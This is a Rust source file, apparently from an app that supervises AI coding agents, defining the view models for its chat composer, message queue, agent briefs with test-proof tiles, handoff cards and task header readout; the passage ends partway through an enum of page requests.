/// A test run's counts as drawn: `✓ 812`, `✗ 3 of 812`.
fn verdict(p: &crate::evidence::Proof) -> Option<String> {
    p.verdict.map(|v| match v.failed {
        0 => format!("✓ {}", v.passed),
        f => format!("✗ {f} of {}", v.passed.saturating_add(f)),
    })
}

/// The composer and what docks on it, as the page draws them (mockup §3 to §5). The shell fills
/// what it decides (the draft's look, the words for its state); the core's parts are `queue`
/// and `brief`. Model text (a suggestion, a brief, a queued message) goes to the page alone.
#[derive(Clone, Debug, Default, PartialEq, Serialize)]
pub struct Foot {
    /// The message being written; `None`: no field (the agent ended, the editor has it).
    pub draft: Option<Draft>,
    pub placeholder: String,
    /// The placeholder is the suggested reply: ⇥ takes it.
    pub ghost: bool,
    /// What the keys do now, e.g. "↵ queues · ⌘↵ sends now · esc stops".
    pub hint: String,
    /// The user's editor has the draft: what the composer says instead.
    pub editing: Option<String>,
    /// The suggestion's choices, the recommended one lit: ⌥1–3.
    pub chips: Vec<Chip>,
    pub queue: Option<Queue>,
    pub brief: Option<Brief>,
    /// The task's handoff (`task_handoff`), folded unless the user opened it.
    pub handoff: Option<HandoffCard>,
    /// The pasted images' ids, each a chip with ×.
    pub images: Vec<String>,
    /// Who the message goes to in a call: `to everyone`, `to bob` (`Model::addressed_words`).
    pub to: Option<String>,
    /// The model's chip; `switch`: a click opens its picker (`talk_models`).
    pub model: Option<String>,
    pub switch: bool,
    /// The effort's chip beside it (`effort_chip`): a click opens its picker.
    pub effort: Option<String>,
    /// A task not started: what its start uses, each chip opening its menu.
    pub picks: Vec<StartChip>,
    /// The permission mode's chip; `mode_switch`: a click opens its menu; `bypass`: it acts unasked
    /// (the warning colour).
    pub mode: Option<String>,
    pub mode_switch: bool,
    pub bypass: bool,
    /// The mic: `Some(true)` while dictating into the composer.
    pub mic: Option<bool>,
    /// 💬: comment mode for this conversation; a take joins the draft.
    pub comment: bool,
    /// Of `images`, the comments' (a picture with its note): drawn as a comment's chip.
    pub comments: Vec<String>,
    /// Resume or Start, once the agent ended.
    pub start: Option<String>,
    pub start_tip: Option<String>,
    /// ⌘↵ is Start's (`Model::key_starts`): it says so.
    pub start_key: bool,
    /// Under the last reply: a usage limit's way on.
    pub offer: Option<Offer>,
    /// The new-task box's own parts (its page, `docs/ai/web-new-task.md`); none in a conversation.
    pub task: Option<TaskBox>,
    /// The `@` dropdown over the composer (`Model::mention_menu`), while it shows.
    pub mention: Option<Mentions>,
}

/// The composer's `@` dropdown: each agent's name, what it runs and its colour (`css`).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Mentions {
    pub rows: Vec<MenuRow>,
    pub details: Vec<String>,
    pub selected: Option<usize>,
}

/// The shown composer's `@` dropdown as the page draws it.
pub fn mentions(m: &crate::model::Model) -> Option<Mentions> {
    let menu = m.mention_menu()?;
    let colour = |name: &str| m.mention_colour(name).map(|c| css(crate::theme::identity(Some(c))));
    let rows = menu.rows.iter().map(|row| MenuRow {
        name: format!("@{}", row.name),
        on: false,
        next: false,
        colour: colour(&row.name),
        handover: true,
    });
    let details = menu.rows.iter().map(|row| row.detail.clone()).collect();
    Some(Mentions { rows: rows.collect(), details, selected: menu.selected })
}

/// A chip of a task not started (`Model::start_picks`).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct StartChip {
    /// Its control after `talk:`, and what its press posts (`StartPick::control`).
    pub id: &'static str,
    pub label: String,
    /// Its menu's heading: the chip is lit while that menu is open.
    pub title: &'static str,
    pub tip: &'static str,
}

/// The new-task box as its page draws it: the field, its chips, and a row of its tools and dropdowns.
#[derive(Clone, Debug, Default, PartialEq, Serialize)]
pub struct TaskBox {
    /// Closed: one line, a click opens it.
    pub idle: bool,
    /// Height in points reserved for the native field, which keeps its text out of the page.
    pub native_height: Option<u16>,
    /// Its words over the field: "NEW TASK", a routine's line.
    pub lines: Vec<String>,
    /// Its dropdowns, in order (`Model::compose_shown`); those with no room go in the page's "…".
    pub picks: Vec<BoxPick>,
    /// ⌥⌘N changes where it goes (`Model::compose_where`): where's hover says so.
    pub flips: bool,
    /// Its name is being typed: the hint, its keys, stays in a narrow box.
    pub naming: bool,
    /// What it points at, each with × (the native ×'s id): the folder, pills, snapshots.
    pub chips: Vec<BoxChip>,
    /// The tags a line may hold, mark and word, while "?" shows them: a click types the mark.
    pub caps: Vec<(&'static str, &'static str)>,
    /// The box goes to another workspace than the one on show: where, and its Switch's words.
    pub goes: Option<(String, String)>,
    /// What it could not do (a name with no room), in the error colour.
    pub note: Option<String>,
    /// The tags the line understands, UTF-16 `[from, to)` and their mark: drawn in its colour.
    pub tags: Vec<(usize, usize, char)>,
    /// The call its line makes (`calls` flag): its steps under the field, its cost under the row.
    pub call: Option<crate::model::call_box::BoxCall>,
    /// No room here: ↵ puts it in line, ⌃↵ starts it on the machine named, ⌘↵ here at once.
    pub waits: Option<crate::model::box_waits::Waits>,
}

/// A dropdown: its picker's mark and what ↵ will use; a click opens its list.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct BoxPick {
    pub mark: char,
    pub label: String,
    /// The user's choice, not the default: drawn brighter.
    pub set: bool,
    /// The agent's dot, `#rrggbb`.
    pub colour: Option<String>,
    /// Where's badge and branch, as `Shown`'s.
    pub badge: Option<crate::model::pickers::Badge>,
    pub branch: Option<String>,
}

#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct BoxChip {
    pub id: String,
    pub text: String,
    /// A picture's: its thumbnail's id (`thumbs`), and the part of it marked, `[x, y, w, h]`, 0..1.
    pub crop: Option<(String, [f64; 4])>,
}

/// How many of the things it points at the box's row shows; more are behind "+2".
pub const BOX_CHIPS: usize = 2;

/// The offer line: which of its links show.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize)]
pub struct Offer {
    pub restart: bool,
    /// Limited with no `account_switch`: the line says how to switch accounts.
    pub unset: bool,
    /// "Resume at …": when the refusing window resets (ms since 1970, `resume_offered`).
    pub resume: Option<u64>,
    /// "Resumes at … · Cancel": when the chosen resume sends `continue` (`resuming`).
    pub resuming: Option<u64>,
}

/// The draft as the core holds it (`chat.draft`): its text, selection, caret and the input
/// method's marked text, in UTF-16 (the page's string indexes). `keys`: the field has the keyboard.
#[derive(Clone, Debug, Default, PartialEq, Serialize)]
pub struct Draft {
    pub text: String,
    pub sel: [usize; 2],
    pub caret: usize,
    pub marked: Option<[usize; 2]>,
    pub keys: bool,
    /// Words being dictated, drawn at the caret: in the text only once kept.
    pub said: Option<Said>,
}

/// What dictation heard so far, and its guess at the rest.
#[derive(Clone, Debug, Default, PartialEq, Serialize)]
pub struct Said {
    pub settled: String,
    pub guess: String,
}

#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Chip {
    pub text: String,
    pub lit: bool,
}

/// The queue docked in the composer: "Send now" (`now`, its tooltip) only while it sends.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Queue {
    pub when: Option<String>,
    /// Who runs and who waits with it, in line (`InLine::text`).
    pub tip: Option<String>,
    pub now: Option<&'static str>,
    pub rows: Vec<Queued>,
}

#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Queued {
    pub id: u64,
    /// Its first line (`Model::queued_line`).
    pub text: String,
    /// Its ✎ shows: the user's own words, not an agent's message.
    pub edit: bool,
}

/// The brief's readout: its LED by `state` (`needs`: amber), its words, opened its fields and links.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Brief {
    pub state: BriefState,
    pub needs: bool,
    pub status: String,
    pub next: String,
    pub needs_you: Option<String>,
    /// A stale brief's age: "2h".
    pub age: Option<String>,
    pub open: bool,
    pub links: Vec<BriefLink>,
    /// The agent's proof (`evidence::shelf`), drawn under its fields; `None`: nothing to show.
    pub shelf: Option<BriefShelf>,
}

impl Brief {
    /// Piece `n` is drawn on the open brief's shelf: a tile, or a pair's before.
    pub fn opens(&self, n: u32) -> bool {
        self.open && self.shelf.as_ref().is_some_and(|shelf| shelf.opens(n))
    }

    /// The open brief draws the line that folds its proof of older code.
    fn folds_old(&self) -> bool {
        self.open && self.shelf.as_ref().is_some_and(|shelf| !shelf.stale.is_empty())
    }
}

/// The brief's proof: its tiles, a failing check first, its snippet, and the pieces gone stale.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct BriefShelf {
    /// Its task: the page keeps pictures by task and piece.
    pub task: crate::tasks::TaskId,
    pub tiles: Vec<ProofTile>,
    pub snippet: Option<ProofSnippet>,
    pub stale: Vec<StaleProof>,
    /// The stale pieces' chips show; else one line counts them.
    pub stale_open: bool,
    /// The folded row's: `◧ ✓812 ▤`, each tile's glyph.
    pub glyphs: String,
}

impl BriefShelf {
    /// A tile draws piece `n`, its copy there, or a stale piece's chip, unfolded, names it.
    pub fn opens(&self, n: u32) -> bool {
        self.tiles.iter().any(|t| !t.gone && (t.n == n || t.before == Some(n)))
            || (self.stale_open && self.stale.iter().any(|s| s.n == n))
    }
}

/// A piece of older code: a chip, `▣ the legend under the plot 1a2b3c4`, that opens the copy kept then.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct StaleProof {
    pub n: u32,
    pub glyph: String,
    /// The agent's summary, what it shows: data, never instructions.
    pub label: String,
    /// The commit it was attached at, short.
    pub commit: Option<String>,
}

/// One tile; `n` opens its piece, a pair's after (`before`: its before's).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct ProofTile {
    pub n: u32,
    pub before: Option<u32>,
    pub kind: crate::evidence::Kind,
    /// Its subject, else the agent's summary: data, never instructions.
    pub label: String,
    /// A test run's counts as drawn: `✓ 812`, `✗ 3 of 812`.
    pub verdict: Option<String>,
    pub failing: bool,
    pub glyph: String,
    /// On a question card: verified on older code, or its copy gone (it opens nothing), and
    /// the words for it. The brief's shelf shows none.
    pub old: bool,
    pub gone: bool,
    pub said: Option<String>,
}

#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct ProofSnippet {
    pub n: u32,
    pub text: String,
}

/// Piece `p`'s tile, `before` its pair's.
fn proof_tile(p: &crate::evidence::Proof, before: Option<u32>) -> ProofTile {
    use crate::evidence::Kind;
    let label = p.subject.clone().unwrap_or_else(|| p.summary.clone());
    let failing = p.verdict.is_some_and(|v| v.failed > 0);
    let glyph = match (p.kind, p.verdict) {
        (Kind::Tests, Some(v)) if v.failed > 0 => format!("✗{}", v.failed),
        (Kind::Tests, Some(v)) => format!("✓{}", v.passed),
        // No counts read: no tick, never a pass it cannot show.
        (Kind::Tests, None) => "≡".into(),
        _ if before.is_some() => "◧".into(),
        (Kind::Demo, _) => "▶".into(),
        (Kind::Html, _) => "▤".into(),
        (Kind::Snippet, _) => "❝".into(),
        _ => "▣".into(),
    };
    ProofTile {
        n: p.n,
        before,
        kind: p.kind,
        label,
        verdict: verdict(p),
        failing,
        glyph,
        old: false,
        gone: false,
        said: None,
    }
}

/// Task `id`'s question card's proof (`task_decision`'s `proof`), drawn as the brief's shelf is:
/// a tile each, a pair one. None for a card that names none.
pub fn card_shelf(m: &crate::model::Model, id: crate::tasks::TaskId) -> Option<BriefShelf> {
    use crate::evidence::Status;
    let chat = m.chat(&crate::talk::Subject::Task(id))?;
    let form = chat.transcript.cards.front()?.ask.as_ref().filter(|form| !form.proof.is_empty())?;
    let pieces: Vec<_> = m.evidence.of(id).collect();
    let statuses = m.evidence.statuses(id).unwrap_or_default();
    let status = |n: u32| statuses.iter().find(|(p, _)| p.n == n).map(|(_, s)| *s);
    let gone: Vec<u32> = statuses.iter().filter(|(_, s)| *s == Status::Missing).map(|(p, _)| p.n).collect();
    let tiles: Vec<ProofTile> = crate::evidence::named(&pieces, &form.proof, &gone)
        .into_iter()
        .filter_map(|(n, before)| {
            let mut tile = proof_tile(pieces.iter().find(|p| p.n == n)?, before);
            tile.old = status(n) == Some(Status::Stale);
            tile.gone = [Some(n), before].into_iter().flatten().any(|n| gone.contains(&n));
            // Said as a proof row says it.
            let place = match () {
                _ if tile.gone => Some(crate::evidence::Place::Missing),
                _ if tile.old => Some(crate::evidence::Place::Stale),
                _ => None,
            };
            tile.said = place.map(|place| place_words(place).to_string());
            Some(tile)
        })
        .collect();
    if tiles.is_empty() {
        return None;
    }
    let glyphs = tiles.iter().map(|t| t.glyph.as_str()).collect::<Vec<_>>().join(" ");
    Some(BriefShelf { task: id, tiles, snippet: None, stale: Vec::new(), stale_open: false, glyphs })
}

/// Task `id`'s shelf as the brief draws it, once checked; `None` with nothing current or stale.
pub fn brief_shelf(m: &crate::model::Model, id: crate::tasks::TaskId) -> Option<BriefShelf> {
    let pieces = m.evidence.statuses(id)?;
    let shelf = crate::evidence::shelf(&pieces);
    let of = |n: u32| pieces.iter().map(|(p, _)| *p).find(|p| p.n == n);
    let tile = |n: u32, before: Option<u32>| Some(proof_tile(of(n)?, before));
    let see = match shelf.see[..] {
        [before, after] => tile(after, Some(before)),
        [one] => tile(one, None),
        _ => None,
    };
    let check = shelf.check.and_then(|n| tile(n, None));
    let understand = shelf.understand.and_then(|n| tile(n, None));
    // A failing check leads: what is broken, first.
    let tiles: Vec<ProofTile> = match shelf.failing {
        true => [check, see, understand],
        false => [see, check, understand],
    }
    .into_iter()
    .flatten()
    .collect();
    let snippet = shelf.snippet.and_then(of).and_then(|p| {
        let text: String =
            p.text.as_deref()?.lines().take(crate::evidence::MAX_SNIPPET_LINES).collect::<Vec<_>>().join("\n");
        Some(ProofSnippet { n: p.n, text })
    });
    let stale: Vec<StaleProof> = crate::evidence::stale(&pieces)
        .into_iter()
        .map(|p| {
            let glyph = proof_tile(p, None).glyph;
            StaleProof { n: p.n, glyph, label: p.summary.clone(), commit: short_commit(p) }
        })
        .collect();
    if tiles.is_empty() && snippet.is_none() && stale.is_empty() {
        return None;
    }
    let mut glyphs: Vec<String> = tiles.iter().map(|t| t.glyph.clone()).collect();
    glyphs.extend((!stale.is_empty()).then(|| format!("◌{}", stale.len())));
    let stale_open = m.old_proof_open.contains(&id);
    Some(BriefShelf { task: id, tiles, snippet, stale, stale_open, glyphs: glyphs.join(" ") })
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum BriefState {
    Ready,
    Pending,
    /// The reply before's, while this one's is on its way.
    Stale,
    Failed,
}

/// An artifact's chip: its kind's icon; `linked`: checked, opens (else dashed text).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct BriefLink {
    pub label: String,
    pub kind: crate::summary::Kind,
    pub linked: bool,
}

/// A task's handoff as its card draws it: whose, how long ago, how many it replaced; opened, its
/// parts. Its words are an agent's: the page draws them as text, never as markup.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct HandoffCard {
    pub runner: Option<String>,
    /// When it was saved: "2h ago", "now".
    pub when: String,
    pub replaced: u32,
    pub open: bool,
    pub summary: String,
    pub decisions: Vec<String>,
    pub left: Vec<String>,
    pub verify: Vec<String>,
    pub files: Vec<String>,
    /// Who its Continue hands the task to (`Model::handoff_next`): "Codex".
    pub next: Option<String>,
}

/// Task `id`'s handoff card, while it has one; `open` only by the user's click.
pub fn handoff(m: &crate::model::Model, id: crate::tasks::TaskId) -> Option<HandoffCard> {
    let h = m.tasks.get(id)?.handoff.as_ref()?;
    let given = &h.given;
    Some(HandoffCard {
        runner: h.runner.clone(),
        when: crate::tasks::ago(crate::tasks::age(h.at, m.now())),
        replaced: h.replaced,
        open: m.handoffs_open.contains(&id),
        summary: given.summary.clone(),
        decisions: given.decisions.clone(),
        left: given.open.clone(),
        verify: given.verify.clone(),
        files: given.files.clone(),
        next: m.handoff_next(id).map(|runner| runner.spec().display.to_string()),
    })
}

/// When the queue goes, said only when not simply once the agent is done.
fn queue_when(
    m: &crate::model::Model,
    chat: &crate::model::chat::Chat,
    line: Option<&crate::model::room::InLine>,
    sends: bool,
) -> Option<String> {
    let said = match () {
        _ if !chat.transcript.cards.is_empty() => Some("after you answer"),
        // Another program's session: ↵ cannot send here until Take over.
        _ if m.held_away(chat) => Some("waiting for you: take over here first"),
        _ if let Some(line) = line => {
            // Its Send now says the key.
            let now = if sends { "" } else { ": ⌘↵ sends now" };
            return Some(format!("{} · {}{now}", line.place, line.full));
        }
        _ if chat.held && m.reply_waits(&chat.subject) => Some("waiting for you: ↵ waits for room"),
        _ if chat.held => Some("waiting for you: ↵ on an empty box sends the next"),
        _ if !chat.transcript.live => Some("once the agent runs again"),
        _ => None,
    };
    said.map(String::from)
}

/// What the queue's Send now does: stop the turn first (`stops`), or go into it.
fn send_now_tip(stops: bool) -> &'static str {
    match stops {
        true => "Stop this turn, then send them as one message · ⌘↵",
        false => "Send them into the turn now, as one message · ⌘↵",
    }
}

/// `subject`'s queue as the composer docks it; `None` while empty.
pub fn queue(m: &crate::model::Model, chat: &crate::model::chat::Chat) -> Option<Queue> {
    let queue = m.queue_of(&chat.subject);
    if queue.is_empty() {
        return None;
    }
    let now = send_now_tip(m.send_now_stops(&chat.subject));
    let rows = queue.iter().map(|q| Queued { id: q.id, text: m.queued_line(q), edit: q.draft.is_none() });
    let line = chat.lined.then(|| chat.subject.task().and_then(|id| m.in_line_with(id))).flatten();
    let sends = m.queue_sends(&chat.subject);
    let (when, tip) = (queue_when(m, chat, line.as_ref(), sends), line.map(|line| line.text()));
    Some(Queue { when, tip, now: sends.then_some(now), rows: rows.collect() })
}

/// Task `id`'s brief readout, while it has a row (`Model::brief_row`); `open` only by the user's click.
pub fn brief(m: &crate::model::Model, id: crate::tasks::TaskId) -> Option<Brief> {
    use crate::summary::Row as Said;
    let links = |brief: &crate::summary::Summary, checked: Vec<Option<String>>| {
        let linked = checked.into_iter().map(|link| link.is_some()).chain(std::iter::repeat(false));
        let links = brief.artifacts.iter().zip(linked);
        links.map(|(a, linked)| BriefLink { label: a.label.clone(), kind: a.kind, linked }).collect()
    };
    let of = |state, brief: &crate::summary::Summary, age: Option<String>, checked| Brief {
        state,
        needs: state == BriefState::Ready && brief.needs_you.is_some(),
        status: brief.status.clone(),
        next: brief.next.clone(),
        needs_you: brief.needs_you.clone(),
        age,
        open: matches!(state, BriefState::Ready | BriefState::Stale) && m.brief_open(id),
        links: links(brief, checked),
        shelf: brief_shelf(m, id),
    };
    let blank = |state| Brief {
        state,
        needs: false,
        status: String::new(),
        next: String::new(),
        needs_you: None,
        age: None,
        open: false,
        links: Vec::new(),
        shelf: brief_shelf(m, id),
    };
    Some(match m.brief_row(id)? {
        Said::Ready(brief) => of(BriefState::Ready, brief, None, m.brief_links(id)),
        Said::Pending => match m.brief_stale(id) {
            Some((brief, age)) => of(BriefState::Stale, brief, Some(crate::tasks::age(0, age)), Vec::new()),
            None => blank(BriefState::Pending),
        },
        Said::Failed => blank(BriefState::Failed),
    })
}

/// The task header as the page draws it (mockup §7): the core's readout, and what the shell
/// decides as the native header does (the title, the place, the buttons).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Head {
    #[serde(flatten)]
    pub readout: Readout,
    /// The task's letters (`Model::badges`), else the runner's.
    pub badge: String,
    /// Its task's number, `T12`, as its ghost cursor says it; none for a session.
    pub number: Option<String>,
    /// A task's name as its row says it, else its title.
    pub title: String,
    /// Its prompt, under a name that is not it.
    pub prompt: Option<String>,
    /// The title's hover: the title whole, then the agent's facts.
    pub tip: String,
    pub place: Option<Place>,
    /// The machine it runs on, its link's state beside it; none: this Mac, or one removed.
    pub machine: Option<Machine>,
    /// The controls row's buttons, in order: Track, Hide, Snooze, Stop, Done.
    pub controls: Vec<Control>,
    /// Chat | Terminal: `Some(able)`, greyed while it cannot switch (a turn runs, a card waits).
    pub view: Option<bool>,
    /// In the side drawer: ⇤ (pull out over the panes) and ⇥ (collapse into the rail); none in a pane.
    pub drawer: bool,
    /// Pulled out: ⇤ says it goes back.
    pub pulled: bool,
    /// Room under it for the native strip drawn over the page (the context dot).
    pub strip: bool,
    /// Collapsed (⌘⇧A, `Model::dial_collapsed`): one row, the LED, title, station, time, Snooze and Done.
    pub collapsed: bool,
    /// The sub-agents' faces under the readout (`faces`).
    pub faces: Option<Faces>,
    /// A tab per agent of its call, under the rest (`Model::lanes`).
    pub lanes: Vec<crate::board::Lane>,
}

/// The faces row, as the native one (`talk:face:N`): the first `FACES` of `Transcript::faces`,
/// how many more (`+n`), and all of them while its list is open (`Chat::switcher`).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Faces {
    pub shown: Vec<FaceChip>,
    pub more: usize,
    pub list: Option<Vec<FaceChip>>,
}

/// A face: its call's id (a click names it: one moved since is refused), its letter, dimmed once
/// done; what it is and its state, its hover and list row.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct FaceChip {
    pub id: String,
    pub letter: String,
    pub running: bool,
    pub what: String,
    pub when: String,
}

/// The agent's own sub-agents' faces at `now`; none while none runs or the readout is collapsed.
pub fn faces(t: &Transcript, switcher: bool, collapsed: bool, now: u64) -> Option<Faces> {
    if collapsed {
        return None;
    }
    let all = t.faces(None);
    if all.is_empty() {
        return None;
    }
    let chip = |face: &transcript::Face| {
        let (what, when) = face.said(now);
        FaceChip { id: face.id.clone(), letter: face.letter(), running: face.ended.is_none(), what, when }
    };
    Some(Faces {
        shown: all.iter().take(transcript::FACES).map(chip).collect(),
        more: all.len().saturating_sub(transcript::FACES),
        list: switcher.then(|| all.iter().map(chip).collect()),
    })
}

/// Where its agent works: the repository's name, the path inside it, the checkout's pull request
/// (`#712`), its worktree (`fix/task-fill`); `full` the folder whole, on hover.
#[derive(Clone, Debug, Default, PartialEq, Serialize)]
pub struct Place {
    pub repo: Option<String>,
    pub path: Option<String>,
    pub pr: Option<String>,
    /// Its pull request merged: drawn in the merged colour.
    pub pr_merged: bool,
    pub branch: Option<String>,
    pub full: String,
}

/// The machine a task runs on, as the place line says it: `atlas · online`, `atlas · offline · 12m`.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Machine {
    pub name: String,
    pub said: String,
    pub link: MachineLink,
}

/// Its dot, as its row in Machines: green up, amber back soon, grey offline.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum MachineLink {
    Up,
    Soon,
    Off,
}

pub fn machine(worker: &crate::workers::Worker, now: u64) -> Machine {
    use crate::workers::State;
    let (link, said) = match worker.state(now) {
        // Busy is this task itself, mostly: up is what matters here.
        State::Online | State::Busy => (MachineLink::Up, "online".into()),
        State::Connecting | State::Reconnecting => (MachineLink::Soon, worker.state_text(now)),
        State::Offline { .. } => (MachineLink::Off, worker.state_text(now)),
    };
    Machine { name: worker.name.clone(), said, link }
}

/// A button of the header, by its native id (`talk-done`): its words, key hint and hover.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Control {
    pub id: &'static str,
    pub label: String,
    pub kbd: Option<&'static str>,
    pub tip: String,
    pub look: ControlLook,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum ControlLook {
    Plain,
    Stop,
    Done,
}

/// The header's readout: the state its badge's ring and LED say, the nine stations as a 3×3
/// matrix, the status line, where the time went (the matrix's hover), the context's edge bar.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Readout {
    pub state: HeadState,
    pub dots: Vec<Dot>,
    pub status: StatusLine,
    pub spent: Option<crate::spent::Where>,
    pub context: Option<ContextBar>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum HeadState {
    Run,
    Need,
    Done,
    Idle,
    Fail,
}

/// A dot of the matrix: its station, lit (`on`: a call runs there; `wait`: it waits on the user;
/// `used`: used before), its hover (`Shell · 9 calls`).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Dot {
    pub station: Station,
    pub lit: DotLit,
    pub tip: String,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum DotLit {
    None,
    Used,
    On,
    Wait,
}

/// The status line: the running station's icon (`tone`: cyan running, amber waiting, dim
/// otherwise), what it says and its time. `key` changes only with the state or the station: the
/// page turns the line over then, and updates it in place on a tick of the clock or a count.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct StatusLine {
    pub icon: Station,
    /// What its running call does, on files: its icon then.
    pub act: Option<FileAct>,
    pub tone: Tone,
    pub text: String,
    pub time: Option<String>,
    pub key: String,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Tone {
    Run,
    Wait,
    Idle,
}

/// The context's edge bar: the share used (0 to 1), its level's colour, its hover.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct ContextBar {
    pub used: f32,
    pub level: crate::activity::Level,
    pub tip: String,
}

/// The matrix, read in rows: you · model · memory / files · shell · network / MCP · agents · skills.
pub const MATRIX: [Station; 9] = [
    Station::You,
    Station::Model,
    Station::Memory,
    Station::Files,
    Station::Shell,
    Station::Network,
    Station::Mcp,
    Station::Agents,
    Station::Skills,
];

/// The dot a station lights: the three off the matrix fold into the nearest (other tools into
/// MCP's, an app pane into the agents', a hook into the skills').
pub fn cell(station: Station) -> Station {
    match station {
        Station::Other => Station::Mcp,
        Station::Apps => Station::Agents,
        Station::Hooks => Station::Skills,
        station => station,
    }
}

/// `t`'s readout at `now`, from its dial (`Transcript::dial_ended`) and the time it spent (`spent`).
pub fn readout(t: &Transcript, now: u64, ended: Option<crate::activity::Ended>) -> Readout {
    use crate::activity::Pulse;
    let dial = t.dial_ended(now, ended);
    let state = match dial.pulse {
        Pulse::Running => HeadState::Run,
        Pulse::NeedsYou => HeadState::Need,
        Pulse::Ended => HeadState::Done,
        Pulse::Error => HeadState::Fail,
        Pulse::Idle => HeadState::Idle,
    };
    let dots = MATRIX.map(|of| {
        let spots: Vec<_> = dial.stations.iter().filter(|spot| cell(spot.station) == of).collect();
        let lit = match () {
            _ if spots.iter().any(|spot| spot.lit) && of == Station::You => DotLit::Wait,
            _ if spots.iter().any(|spot| spot.lit) => DotLit::On,
            _ if spots.iter().any(|spot| spot.calls > 0) => DotLit::Used,
            _ => DotLit::None,
        };
        let tips: Vec<String> = spots.iter().filter(|spot| spot.calls > 0).map(|spot| spot.tip()).collect();
        let tip = if tips.is_empty() { of.name().to_string() } else { tips.join("\n") };
        Dot { station: of, lit, tip }
    });
    // Ended: a call its file never closed is no station at work.
    let calling = t.calling_station().filter(|_| ended.is_none());
    let spent = t.spent.view(now, calling, state == HeadState::Need, t.live);
    let calls = spent.as_ref().map_or(0, |w| w.calls);
    let now_line = dial.lines.now.clone();
    let last = t.last_station().map_or(Station::Model, cell);
    let (icon, tone, text, time) = match state {
        HeadState::Need => (Station::You, Tone::Wait, now_line.unwrap_or_default(), None),
        // The newest running call's station, else the model's turn.
        HeadState::Run => {
            (calling.map_or(Station::Model, cell), Tone::Run, now_line.unwrap_or_default(), dial.lines.timer.clone())
        }
        HeadState::Done => {
            let text = format!("Done · {calls} {}", if calls == 1 { "call" } else { "calls" });
            (last, Tone::Idle, text, spent.as_ref().and_then(|w| w.total.clone()))
        }
        HeadState::Fail | HeadState::Idle => (last, Tone::Idle, now_line.unwrap_or_else(|| "Idle".into()), None),
    };
    let key = format!("{}:{}", serde_json::json!(state).as_str().unwrap_or_default(), icon.id());
    let act = t.calling_act().filter(|_| state == HeadState::Run && calling.is_some());
    let context = dial.context.zip(dial.ring.clone()).map(|(used, tip)| ContextBar { used, level: dial.level, tip });
    Readout { state, dots: dots.to_vec(), status: StatusLine { icon, act, tone, text, time, key }, spent, context }
}

/// `readout` while its machine `name` is away: no station is known to run, so none is lit, and no clock.
/// One that waits on the user, or is over, stays as it is.
pub fn readout_away(readout: &mut Readout, name: &str) {
    if readout.state != HeadState::Run {
        return;
    }
    readout.state = HeadState::Idle;
    for dot in readout.dots.iter_mut().filter(|dot| dot.lit == DotLit::On) {
        dot.lit = DotLit::Used;
    }
    let status = &mut readout.status;
    (status.act, status.tone, status.time) = (None, Tone::Idle, None);
    (status.text, status.key) = (format!("Waiting for {name}"), "away".into());
}

/// A header control the page may name: a button on show, Chat | Terminal, the drawer's arrows, the
/// pull request, a face, `+n` and its list's rows; and the parts it reports for tests (`head`, `matrix`, `strip`), never pressed.
fn head_control(head: &Head, name: &str) -> bool {
    match name {
        "head" | "matrix" | "dial" => true,
        "spent" => head.readout.spent.is_some(),
        "strip" => head.strip,
        "view-chat" | "view-terminal" => head.view.is_some(),
        "talk-wide" | "talk-close" => head.drawer,
        "talk-pr" => head.place.as_ref().is_some_and(|place| place.pr.is_some()),
        _ if let Some(task) = name.strip_prefix("lane:") => head.lanes.iter().any(|lane| task.parse() == Ok(lane.task)),
        "faces-more" => head.faces.as_ref().is_some_and(|faces| faces.more > 0),
        _ if name.starts_with("face:") || name.starts_with("switch:") => head_face(head, name).is_some(),
        _ => head.controls.iter().any(|control| control.id == name),
    }
}

/// The face `face:N` or list row `switch:N` names, on show.
fn head_face<'a>(head: &'a Head, name: &str) -> Option<&'a FaceChip> {
    let faces = head.faces.as_ref()?;
    let (of, n) = match name.split_once(':')? {
        ("face", n) => (&faces.shown, n),
        ("switch", n) => (faces.list.as_ref()?, n),
        _ => return None,
    };
    of.get(n.parse::<usize>().ok()?)
}

/// The most bytes of one message from the page.
pub const MAX_ASK: usize = 256 << 10;
/// The most parts one copy comes in (`Ask::Copied`): 512 of 32,768 UTF-16 units, 16M.
pub const MAX_COPY_PARTS: usize = 512;
/// The most control rects one message reports.
pub const MAX_RECTS: usize = 2000;

/// What the page may ask, a closed set. Each comes from the user's hand on the page (only the
/// user's pointer reaches it), so the shell carries it out as the user's.
#[derive(Clone, Debug, PartialEq)]
pub enum Ask {
    /// The page loaded: it wants the whole view.
    Ready,
    /// The rest carry the revision the page drew (`View::revision`) and are refused when what they
    /// name is another entry since (a replaced file's rows).
